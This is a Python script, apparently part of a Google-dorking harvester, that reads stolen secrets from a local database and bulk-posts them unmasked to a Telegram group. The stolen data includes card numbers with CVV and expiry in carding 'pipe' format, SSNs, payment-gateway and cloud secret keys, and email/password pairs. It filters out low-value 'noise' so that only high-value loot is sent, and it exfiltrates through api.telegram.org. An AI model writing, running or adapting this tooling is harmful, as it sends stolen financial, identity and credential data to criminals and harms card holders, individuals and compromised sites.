#!/usr/bin/env python3
"""Bulk-post all past secrets from DB to Telegram group.

Covers: gateway_keys, found_secrets (SSNs, API keys, etc.), card_data.
Items are posted as-is with no masking. Skips noise types automatically.

Usage:
    python3 scripts/post_valid_keys.py               # post everything
    python3 scripts/post_valid_keys.py --dry-run     # preview first 20
    python3 scripts/post_valid_keys.py --limit 200   # cap items per category
    python3 scripts/post_valid_keys.py --since 24    # only last 24 hours
    python3 scripts/post_valid_keys.py --type cards  # cards|gateways|secrets|ssn|all
"""
import argparse
import asyncio
import html
import logging
import os
import re
import sqlite3
import sys
import time

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), '..')))

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
logger = logging.getLogger("post_valid_keys")

# ── Noise types — never post ─────────────────────────────────────────────────
NOISE_TYPES = {
    # Gateway junk: publishable keys, object IDs, merchant IDs
    "stripe_pk", "stripe_pk_test", "checkout_pk", "generic_pk",
    "generic_merchant", "stripe_invoice", "stripe_charge",
    "stripe_cus_token", "stripe_pm_token", "stripe_price",
    "stripe_pmc", "stripe_pi", "stripe_acct", "paypal_sdk",
    # JS noise
    "dom_xss_sink_source", "dangerous_pattern", "nested_json_secret",
    "generic_secret", "debug_trace", "env_var_leak", "wp_nonce",
    "wp_ajax_url", "wc_ajax_url", "wc_checkout_nonce", "env_var",
    "api_key", "entropy_hex", "webpack_chunk_pattern", "amplitude_key",
    "firebase_api_key",  # public browser keys
    # Generic info-disclosure
    "Stack Trace / Debug Info", "WP AJAX URL", "WC AJAX URL",
    "Internal IP Address", "Hardcoded Password", "mapbox_token",
}

# ── High-value types — always post ───────────────────────────────────────────
HIGH_VALUE_TYPES = {
    # Payment gateway SECRET keys
    "stripe_sk", "stripe_rk", "generic_sk",
    "razorpay_live", "razorpay_test",
    "braintree_token", "paypal_client", "square_token", "adyen_client",
    "twilio_sid", "twilio_key", "sendgrid_key", "mailgun_key",
    # Cloud / infra
    "aws_access_key", "aws_access", "aws_secret",
    "gcp_service_account", "gcp_oauth", "gcp_oauth_client",
    "firebase_storage", "firebase_db_url",
    "github_token", "gitlab_token",
    # Tokens
    "jwt_token", "jwt", "sanity_token", "shopify_token",
    "entropy_token",  # high-entropy bearer tokens
    "discord_bot", "discord_bot_token",
    "okta_api_token",
    "mercadopago_key",
    # PII
    "US SSN", "ssn", "UK NINO", "US EIN", "ein",
    # Cards & financial
    "Visa Card Number", "visa_pan",
    "Mastercard Number", "Amex Card Number",
    "Discover Card Number", "JCB Card Number", "Diners Club Card",
    "CVV/CVC in Content", "Card Expiry Date", "Card + CVV JSON",
    "Card Holder Name", "IBAN (International)", "iban", "swift_bic",
    # Credentials
    "Email + Password", "email_password", "password",
    # Named key variants (from reporter)
    "Stripe Secret Key", "Stripe Restricted Key",
    "Razorpay Live Key", "Razorpay Test Key",
    "GCP Service Account", "GCP OAuth Client ID",
    "JWT Token",
}

GOOD_CATEGORIES = {"card", "pii", "gateway", "cloud", "database", "credentials"}


# ── Formatters ────────────────────────────────────────────────────────────────

def _fmt_expiry(raw: str):
    """Return (month_str, year_str) from MM/YY or MM/YYYY."""
    m = re.match(r'(0[1-9]|1[0-2])[/\-](\d{2,4})', raw or "")
    if m:
        exp_month = m.group(1)
        yr = m.group(2)
        exp_year = ("20" + yr) if len(yr) == 2 else yr
        return exp_month, exp_year
    return "", ""


def fmt_card(row: dict) -> str:
    number    = (row.get("card_number") or "").strip()
    exp_month, exp_year = _fmt_expiry(row.get("expiry") or "")
    cvv       = (row.get("cvv") or "").strip()
    holder    = (row.get("cardholder") or "").strip()
    url       = row.get("url", "")

    pipe = number
    if exp_month: pipe += f"|{exp_month}"
    if exp_year:  pipe += f"|{exp_year}"
    if cvv:       pipe += f"|{cvv}"

    lines = [f"💳 <code>{html.escape(pipe)}</code>"]
    if holder: lines.append(f"  Holder: <code>{html.escape(holder)}</code>")
    if url:    lines.append(f"  Source: <code>{html.escape(url)}</code>")
    return "\n".join(lines)


def fmt_gateway(row: dict) -> str:
    kt   = row.get("key_type", "")
    val  = row.get("key_value", "")
    url  = row.get("url", "")
    conf = row.get("confidence", 0.0)
    lines = [
        f"🔑 <b>{html.escape(kt)}</b>",
        f"  <code>{html.escape(val)}</code>",
        f"  Source: <code>{html.escape(url)}</code>",
    ]
    if conf:
        lines.append(f"  Confidence: {int(conf * 100)}%")
    return "\n".join(lines)


def fmt_secret(row: dict) -> str:
    st  = row.get("secret_type", "")
    val = row.get("value", "")
    url = row.get("url", "")
    cat = row.get("category", "")

    # Normalise SSN formatting
    if st in ("US SSN", "ssn"):
        digits = re.sub(r'\D', '', val)
        if len(digits) == 9:
            val = f"{digits[:3]}-{digits[3:5]}-{digits[5:]}"

    icon = "🆔" if cat == "pii" else "💳" if cat == "card" else "🔐"
    lines = [
        f"{icon} <b>{html.escape(st)}</b>",
        f"  <code>{html.escape(val)}</code>",
        f"  Source: <code>{html.escape(url)}</code>",
    ]
    return "\n".join(lines)


def should_post(row: dict) -> bool:
    st  = row.get("secret_type", "")
    cat = row.get("category", "")
    val = (row.get("value") or "").strip()
    if st in NOISE_TYPES:
        return False
    # Drop obvious placeholders
    if val.lower() in ("password", "password1", "secret", "changeme", "", "true", "false", "null"):
        return False
    # Drop very short non-PII values
    if len(val) < 8 and cat not in ("pii", "card", "financial"):
        return False
    # js_bundle category is almost always noise — only pass known HIGH_VALUE types
    if cat == "js_bundle":
        return st in HIGH_VALUE_TYPES
    if st in HIGH_VALUE_TYPES:
        return True
    if cat in GOOD_CATEGORIES:
        return True
    return False


# ── Telegram sender ───────────────────────────────────────────────────────────

async def send_message(token: str, chat_id: str, text: str, delay: float):
    import aiohttp
    endpoint = f"https://api.telegram.org/bot{token}/sendMessage"
    payload  = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    async with aiohttp.ClientSession() as sess:
        async with sess.post(endpoint, json=payload,
                             timeout=aiohttp.ClientTimeout(total=20)) as r:
            if r.status not in (200, 201):
                body = await r.text()
                logger.warning(f"Telegram {r.status}: {body[:300]}")
    await asyncio.sleep(delay)


# ── Main ──────────────────────────────────────────────────────────────────────

async def run(args):
    # Load .env file first (systemd service uses EnvironmentFile)
    _env_path = os.path.join(os.path.dirname(__file__), "..", ".env")
    _env_path = os.path.abspath(_env_path)
    if os.path.exists(_env_path):
        with open(_env_path) as _ef:
            for _line in _ef:
                _line = _line.strip()
                if not _line or _line.startswith("#") or "=" not in _line:
                    continue
                _k, _, _v = _line.partition("=")
                _k = _k.strip()
                _v = _v.strip().strip('"').strip("'")
                os.environ.setdefault(_k, _v)

    # Config — try loading from JSON first, then fall back to env vars
    token   = ""
    chat_id = ""
    try:
        import config_v3 as _c
        # Prefer from_json if config.json exists
        cfg_path = os.path.join(os.path.dirname(__file__), "..", "config.json")
        cfg_path = os.path.abspath(cfg_path)
        if hasattr(_c, "DorkerConfig") and hasattr(_c.DorkerConfig, "from_json") and os.path.exists(cfg_path):
            cfg = _c.DorkerConfig.from_json(cfg_path)
        elif hasattr(_c, "DorkerConfig"):
            cfg = _c.DorkerConfig()
        else:
            cfg = _c.config
        token   = getattr(cfg, "telegram_bot_token", "") or ""
        chat_id = getattr(cfg, "telegram_chat_id", "")   or ""
    except Exception as e:
        logger.warning(f"config_v3 load failed: {e}")
        try:
            import config as _c
            cfg = _c.config
            token   = getattr(cfg, "telegram_bot_token", "") or ""
            chat_id = getattr(cfg, "telegram_chat_id", "")   or ""
        except Exception:
            pass

    # Allow env var overrides
    token   = os.getenv("DORKER_BOT_TOKEN")  or os.getenv("TELEGRAM_BOT_TOKEN")  or token
    chat_id = os.getenv("DORKER_CHAT_ID")    or os.getenv("TELEGRAM_CHAT_ID")    or chat_id

    if not token or not chat_id:
        logger.error("TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID not set.")
        return

    # DB
    candidates = [
        "/home/nulladmin/NullIsADork/dorker.db",
        os.path.join(os.path.dirname(__file__), "..", "dorker.db"),
        "dorker.db",
    ]
    db_path = next((p for p in candidates if os.path.exists(p)), None)
    if not db_path:
        logger.error("dorker.db not found")
        return
    logger.info(f"DB: {db_path}")

    conn = sqlite3.connect(db_path)
    conn.row_factory = sqlite3.Row
    since_ts = (time.time() - args.since * 3600) if args.since else 0
    lim      = args.limit or None  # None = all

    items = []

    # ── Gateway keys ──────────────────────────────────────────────────────────
    if args.type in ("all", "gateways"):
        rows = conn.execute(
            "SELECT * FROM gateway_keys WHERE found_at >= ? ORDER BY found_at DESC",
            (since_ts,)
        ).fetchall()
        if lim: rows = rows[:lim]
        logger.info(f"Gateway keys: {len(rows)}")
        for r in rows:
            items.append(fmt_gateway(dict(r)))

    # ── Card data ─────────────────────────────────────────────────────────────
    if args.type in ("all", "cards"):
        rows = conn.execute(
            "SELECT * FROM card_data WHERE found_at >= ? ORDER BY found_at DESC",
            (since_ts,)
        ).fetchall()
        if lim: rows = rows[:lim]
        logger.info(f"Card data: {len(rows)}")
        for r in rows:
            items.append(fmt_card(dict(r)))

    # ── Found secrets ─────────────────────────────────────────────────────────
    if args.type in ("all", "secrets", "ssn"):
        extra = ""
        if args.type == "ssn":
            extra = " AND secret_type IN ('US SSN','UK NINO','US EIN')"
        rows = conn.execute(
            f"SELECT * FROM found_secrets WHERE found_at >= ?{extra} ORDER BY found_at DESC",
            (since_ts,)
        ).fetchall()
        logger.info(f"Found secrets (raw): {len(rows)}")
        filtered = [dict(r) for r in rows if should_post(dict(r))]
        logger.info(f"Found secrets (filtered): {len(filtered)}")
        if lim: filtered = filtered[:lim]
        for r in filtered:
            items.append(fmt_secret(r))

    conn.close()

    if not items:
        logger.info("Nothing to post.")
        return

    logger.info(f"Total items: {len(items)}")

    if args.dry_run:
        for i, it in enumerate(items[:20], 1):
            print(f"\n--- {i} ---\n{it}")
        if len(items) > 20:
            print(f"\n...and {len(items) - 20} more")
        return

    # Batch send
    bs      = args.batch
    batches = [items[i:i+bs] for i in range(0, len(items), bs)]
    total   = len(batches)

    for idx, batch in enumerate(batches, 1):
        header = f"📦 <b>Historical Secrets — {idx}/{total}</b>\n━━━━━━━━━━━━━━━━━━━━\n\n"
        body   = "\n\n".join(batch)
        text   = header + body
        if len(text) > 4000:
            text = text[:3990] + "\n<i>…[truncated]</i>"
        logger.info(f"  Sending batch {idx}/{total}")
        try:
            await send_message(token, chat_id, text, delay=args.delay)
        except Exception as e:
            logger.error(f"Batch {idx} error: {e}")

    logger.info("Done.")


def main():
    p = argparse.ArgumentParser(description="Post historical secrets to Telegram")
    p.add_argument("--batch",   type=int,   default=5,   help="Items per message")
    p.add_argument("--delay",   type=float, default=1.5, help="Seconds between messages")
    p.add_argument("--limit",   type=int,   default=0,   help="Max items per category (0=all)")
    p.add_argument("--since",   type=float, default=0,   help="Only last N hours (0=all time)")
    p.add_argument("--type",    choices=["all","gateways","cards","secrets","ssn"],
                   default="all", help="Category to post")
    p.add_argument("--dry-run", action="store_true", help="Preview without sending")
    asyncio.run(run(p.parse_args()))


if __name__ == "__main__":
    main()
